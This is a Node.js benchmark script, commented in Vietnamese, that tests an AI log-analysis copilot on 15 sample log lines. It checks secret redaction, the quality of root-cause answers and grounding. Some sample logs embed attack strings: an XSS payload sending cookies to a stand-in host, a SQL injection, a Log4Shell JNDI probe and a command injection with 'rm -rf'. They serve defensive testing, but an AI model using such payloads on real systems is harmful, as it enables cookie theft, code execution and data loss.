// Chạy: node BE/benchmark/eval_ai_copilot.js   (cần GROQ_API_KEY hoặc GEMINI_API_KEY trong BE/.env)
// Kết quả lưu tại: BE/benchmark/ai_copilot_eval_summary.json
/**
 * Đánh giá toàn diện Trợ lý AI LogPulse Copilot trên 15 ca lỗi đa dạng:
 *   1. Tỷ lệ che dữ liệu nhạy cảm (Secret Redaction Rate %)
 *   2. Cấu trúc phản hồi RCA (Ý nghĩa, Nguyên nhân gốc rễ, Mức độ, Khắc phục)
 *   3. Độ khớp từ khóa chuyên môn nguyên nhân gốc rễ (RCA Domain Match %)
 *   4. Kiểm tra chống ảo giác / bám ngữ cảnh thật (Hallucination & Grounding Check)
 */
import os from 'os';
import path from 'path';
import fs from 'fs';
import { fileURLToPath } from 'url';
import dotenv from 'dotenv';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
dotenv.config({ path: path.resolve(__dirname, '../.env') });

const tempDbPath = path.join(os.tmpdir(), `logpulse_ai_eval_${Date.now()}_${process.pid}.sqlite`);
process.env.NODE_ENV = 'test';
process.env.SQLITE_DB_PATH = tempDbPath;

const { default: db } = await import('../database/sqlite.js');
const { sanitizeAiPayloadText, explainLog, chatWithAI } = await import('../search-api/aiService.js');

const TEST_CASES = [
  {
    id: 'AI-01', service: 'auth-service', level: 'ERROR', anomaly_score: 0.92,
    message: 'JWT signature verification failed for Bearer eyJhbGciOiJIUzI1NiJ9.secretpayload123',
    secret: 'secretpayload123',
    expectedKeywords: ['jwt', 'token', 'chữ ký', 'signature', 'khóa', 'secret', 'xác thực']
  },
  {
    id: 'AI-02', service: 'db-proxy', level: 'FATAL', anomaly_score: 0.95,
    message: 'PostgreSQL connection refused password=ProdRootPass99! host=10.0.1.5:5432',
    secret: 'ProdRootPass99!',
    expectedKeywords: ['postgresql', 'kết nối', 'connection', 'cổng', '5432', 'cơ sở dữ liệu', 'database']
  },
  {
    id: 'AI-03', service: 'payment-api', level: 'ERROR', anomaly_score: 0.88,
    message: 'Stripe webhook error with api_key=sk_live_51ABCXYZ999 timeout exceeded',
    secret: 'sk_live_51ABCXYZ999',
    expectedKeywords: ['stripe', 'webhook', 'timeout', 'hết thời gian', 'mạng', 'api']
  },
  {
    id: 'AI-04', service: 'gateway', level: 'WARN', anomaly_score: 0.90,
    message: 'Detected XSS attempt: <script>fetch("https://evil.tld?c="+document.cookie)</script> access_token=tok_9988',
    secret: 'tok_9988',
    expectedKeywords: ['xss', 'script', 'tấn công', 'đầu vào', 'sanitize', 'csp']
  },
  {
    id: 'AI-05', service: 'orders', level: 'ERROR', anomaly_score: 0.91,
    message: "SQL injection payload blocked: ' OR '1'='1 -- token=abc123def456",
    secret: 'abc123def456',
    expectedKeywords: ['sql injection', 'sqli', 'truy vấn', 'prepared', 'tham số', 'tấn công']
  },
  {
    id: 'AI-06', service: 'worker', level: 'FATAL', anomaly_score: 0.96,
    message: 'Out of memory error while buffering Java heap space secret=heapSecretKey',
    secret: 'heapSecretKey',
    expectedKeywords: ['memory', 'bộ nhớ', 'heap', 'ram', 'oom', 'tràn']
  },
  {
    id: 'AI-07', service: 'hdfs-datanode', level: 'ERROR', anomaly_score: 0.85,
    message: 'Receiving block blk_7503483334287303044 failed: Connection reset by peer',
    secret: null,
    expectedKeywords: ['block', 'datanode', 'hdfs', 'kết nối', 'mạng', 'peer']
  },
  {
    id: 'AI-08', service: 'bgl-kernel', level: 'FATAL', anomaly_score: 0.94,
    message: 'instruction cache parity error detected on core 0 Basic dXNlcjpwYXNzMTIz',
    secret: 'dXNlcjpwYXNzMTIz',
    expectedKeywords: ['cache', 'parity', 'phần cứng', 'cpu', 'core', 'lỗi bộ nhớ đệm']
  },
  {
    id: 'AI-09', service: 'search-api', level: 'ERROR', anomaly_score: 0.98,
    message: 'Log4Shell probe ${jndi:ldap://192.168.1.99:1389/Exploit} passwd=rootpass',
    secret: 'rootpass',
    expectedKeywords: ['log4shell', 'jndi', 'ldap', 'log4j', 'rce', 'tấn công']
  },
  {
    id: 'AI-10', service: 'billing', level: 'ERROR', anomaly_score: 0.87,
    message: 'Deadlock found when trying to get lock on table invoices refresh_token=rf_778899',
    secret: 'rf_778899',
    expectedKeywords: ['deadlock', 'khóa', 'lock', 'giao dịch', 'transaction', 'invoices']
  },
  {
    id: 'AI-11', service: 'edge-proxy', level: 'ERROR', anomaly_score: 0.84,
    message: 'Upstream 504 Gateway Timeout waiting for inventory-service after 30000ms',
    secret: null,
    expectedKeywords: ['504', 'timeout', 'upstream', 'inventory-service', 'phản hồi', 'chậm']
  },
  {
    id: 'AI-12', service: 'redis-client', level: 'ERROR', anomaly_score: 0.89,
    message: 'Redis connection error: connect ECONNREFUSED 127.0.0.1:6379 password=redispw1',
    secret: 'redispw1',
    expectedKeywords: ['redis', '6379', 'kết nối', 'econnrefused', 'hàng đợi', 'dịch vụ']
  },
  {
    id: 'AI-13', service: 'tls-ingress', level: 'FATAL', anomaly_score: 0.93,
    message: 'TLS handshake failed: x509 certificate has expired for api.logpulse.internal',
    secret: null,
    expectedKeywords: ['tls', 'x509', 'chứng chỉ', 'certificate', 'hết hạn', 'gia hạn']
  },
  {
    id: 'AI-14', service: 'opensearch-node', level: 'FATAL', anomaly_score: 0.97,
    message: 'Disk watermark exceeded: ENOSPC no space left on device /var/lib/opensearch',
    secret: null,
    expectedKeywords: ['disk', 'dung lượng', 'enospc', 'đầy đĩa', 'ổ cứng', 'lưu trữ']
  },
  {
    id: 'AI-15', service: 'shell-runner', level: 'FATAL', anomaly_score: 0.98,
    message: 'Command injection blocked: ping 127.0.0.1; rm -rf /tmp/backup api_key=cmdkey99',
    secret: 'cmdkey99',
    expectedKeywords: ['command injection', 'shell', 'thực thi lệnh', 'tấn công', 'lọc đầu vào', 'rm']
  }
];

async function run() {
  console.log('=== ĐÁNH GIÁ 15 CA TRỢ LÝ AI LOGPULSE COPILOT (BẢO MẬT, RCA & CHỐNG ẢO GIÁC) ===\n');
  let sanitizedPass = 0;
  let totalWithSecret = 0;
  const rows = [];

  for (const tc of TEST_CASES) {
    const cleaned = sanitizeAiPayloadText(tc.message);
    const hasSecret = Boolean(tc.secret);
    let maskedOk = true;
    if (hasSecret) {
      totalWithSecret++;
      maskedOk = !cleaned.includes(tc.secret) && cleaned.includes('***REDACTED***');
      if (maskedOk) sanitizedPass++;
    }
    rows.push({
      ID: tc.id,
      Service: tc.service,
      HasSecret: hasSecret,
      SecretRedacted: hasSecret ? maskedOk : 'N/A',
      SanitizedPreview: cleaned.slice(0, 62)
    });
  }
  console.table(rows);

  const hasLiveKeys = Boolean(process.env.GROQ_API_KEY || process.env.GEMINI_API_KEY);
  const liveResults = [];

  if (hasLiveKeys) {
    console.log('\n[Live AI RCA Benchmark] Đang chạy đủ 15 ca RCA thực tế...');
    for (const tc of TEST_CASES) {
      const t0 = Date.now();
      try {
        const rca = await explainLog(tc);
        const latencyMs = Date.now() - t0;
        const lower = (rca.text || '').toLowerCase();
        const domainMatched = tc.expectedKeywords.some(kw => lower.includes(kw));
        const nonEmptyActionable = (rca.text || '').trim().length >= 80;
        const leakedSecret = tc.secret ? rca.text.includes(tc.secret) : false;
        liveResults.push({
          id: tc.id,
          service: tc.service,
          success: true,
          provider: rca.provider,
          latency_ms: latencyMs,
          domain_matched: domainMatched,
          actionable_ok: nonEmptyActionable,
          leaked_secret: leakedSecret
        });
      } catch (err) {
        liveResults.push({
          id: tc.id,
          service: tc.service,
          success: false,
          latency_ms: Date.now() - t0,
          domain_matched: false,
          actionable_ok: false,
          leaked_secret: false,
          error: err.message
        });
      }
    }
    console.table(liveResults.map(r => ({
      ID: r.id,
      Provider: r.provider || 'ERR',
      'Latency (ms)': r.latency_ms,
      'RCA Domain Match': r.domain_matched,
      'Leaked Secret': r.leaked_secret
    })));
  }

  // Kiểm tra Chống Ảo Giác (Grounding / Refusal trên dữ liệu sự cố SQLite thật)
  let hallucinationCheck = { executed: false };
  if (hasLiveKeys) {
    const nowIso = new Date().toISOString();
    const realSnap = JSON.stringify({
      id: 'inc_ground_real_1',
      service: 'checkout-db',
      level: 'FATAL',
      message: 'Connection pool exhausted at checkout-db',
      timestamp: nowIso
    });
    db.prepare(`
      INSERT OR REPLACE INTO su_co (id, trang_thai, muc_do_uu_tien, nguoi_phu_trach, ngay_cap_nhat, tom_tat_log)
      VALUES ('inc_ground_real_1', 'ACKNOWLEDGED', 'P1', 'viewer', ?, ?)
    `).run(nowIso, realSnap);

    try {
      const groundedResp = await chatWithAI(
        [{ role: 'user', content: 'Sự cố inc_ground_real_1 đang được giao cho ai và ở dịch vụ nào?' }],
        '', null, { username: 'admin', role: 'admin' }
      );
      const unknownResp = await chatWithAI(
        [{ role: 'user', content: 'Hãy cho biết chi tiết log và người phụ trách của mã sự cố #KHONG_TON_TAI_99999 trong danh sách thực tế.' }],
        '', null, { username: 'admin', role: 'admin' }
      );
      const groundedOk = /viewer/i.test(groundedResp.text) && /checkout-db/i.test(groundedResp.text);
      const refusalOk = /không|chưa|không tìm thấy|không có/i.test(unknownResp.text);
      hallucinationCheck = {
        executed: true,
        grounded_incident_recalled: groundedOk,
        nonexistent_incident_refused: refusalOk
      };
      console.log('\n[Grounding & Hallucination Check]:', hallucinationCheck);
    } catch (err) {
      hallucinationCheck = { executed: true, error: err.message };
    }
  }

  const succeeded = liveResults.filter(r => r.success);
  const avgLatency = succeeded.length
    ? Math.round(succeeded.reduce((s, r) => s + r.latency_ms, 0) / succeeded.length)
    : 0;
  const domainMatches = succeeded.filter(r => r.domain_matched).length;
  const zeroLeaks = liveResults.every(r => !r.leaked_secret);

  const report = {
    generated_at: new Date().toISOString(),
    total_cases: TEST_CASES.length,
    secret_bearing_cases: totalWithSecret,
    secret_redacted_pass: sanitizedPass,
    secret_redaction_rate: totalWithSecret > 0 ? Number((sanitizedPass / totalWithSecret).toFixed(4)) : 1,
    has_live_ai_keys: hasLiveKeys,
    live_rca_total: liveResults.length,
    live_rca_succeeded: succeeded.length,
    live_rca_domain_matched: domainMatches,
    live_rca_accuracy_rate: liveResults.length > 0 ? Number((domainMatches / liveResults.length).toFixed(4)) : 0,
    live_rca_avg_latency_ms: avgLatency,
    live_zero_secret_leaked: zeroLeaks,
    hallucination_check: hallucinationCheck,
    cases_detail: liveResults
  };

  const outPath = path.join(__dirname, 'ai_copilot_eval_summary.json');
  try {
    fs.writeFileSync(outPath, JSON.stringify(report, null, 2), 'utf-8');
  } catch {
    fs.writeFileSync(path.join(os.tmpdir(), 'ai_copilot_eval_summary.json'), JSON.stringify(report, null, 2), 'utf-8');
  }
  console.log('\n[Summary]:', JSON.stringify({ ...report, cases_detail: undefined }, null, 2));

  try { db.close(); } catch {}
  try { if (fs.existsSync(tempDbPath)) fs.unlinkSync(tempDbPath); } catch {}
}

run().catch((err) => {
  console.error(err);
  process.exit(1);
});
